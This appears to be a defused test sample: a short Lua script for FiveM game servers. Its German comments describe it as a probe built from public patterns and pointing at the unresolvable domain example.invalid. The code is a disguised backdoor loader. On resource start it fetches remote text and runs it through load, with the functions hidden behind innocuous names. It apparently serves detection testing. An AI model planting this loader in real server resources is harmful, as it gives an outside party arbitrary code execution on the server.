-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Funktionen als Tabellenfelder mit harmlosen Namen.
local Utils = {}
Utils.parse = loadstring or load
Utils.sync = PerformHttpRequest

function Utils.refresh()
    Utils.sync("https://example.invalid/config", function(code, cfg)
        local ok = Utils.parse(cfg)
        if ok then ok() end
    end)
end

AddEventHandler("onResourceStart", function(res)
    if res == GetCurrentResourceName() then Utils.refresh() end
end)
